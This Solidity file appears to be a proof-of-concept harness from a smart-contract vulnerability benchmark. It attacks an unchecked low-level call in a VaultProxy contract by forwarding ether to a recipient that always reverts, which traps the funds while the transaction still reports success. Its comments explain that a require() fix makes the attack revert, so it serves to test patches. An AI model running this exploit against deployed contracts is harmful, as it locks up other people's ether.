pragma solidity ^0.4.24;
import "../dataset/unchecked_low_level_calls/0xbebbfe5b549f5db6e6c78ca97cac19d1fb03082c.sol";

// Recipient that always rejects incoming ether. Used to force the inner
// low-level call inside VaultProxy.proxy() to fail.
contract Rejector {
    function () public payable { revert(); }
}

// Exploits the unchecked low-level call in Proxy.proxy(): because the return
// value of target.call.value(...)(...) is never checked, a failed forward is
// silently swallowed. The ether meant to be forwarded is trapped in the Vault
// while the transaction still reports success. A correct fix (require(...)) makes
// this transaction revert, so the "lost funds" scenario can no longer happen.
contract UncheckedAttack {
    VaultProxy public vault;
    address public lastTarget;

    constructor(address _vault) public {
        vault = VaultProxy(_vault);
    }

    function attack(address _target) public payable {
        lastTarget = _target;
        // Forward msg.value to a recipient that reverts. On the vulnerable
        // contract this does NOT revert (unchecked call). On a fixed contract
        // (with require) this propagates the revert.
        vault.proxy.value(msg.value)(_target, new bytes(0));
    }

    function () public payable {}
}
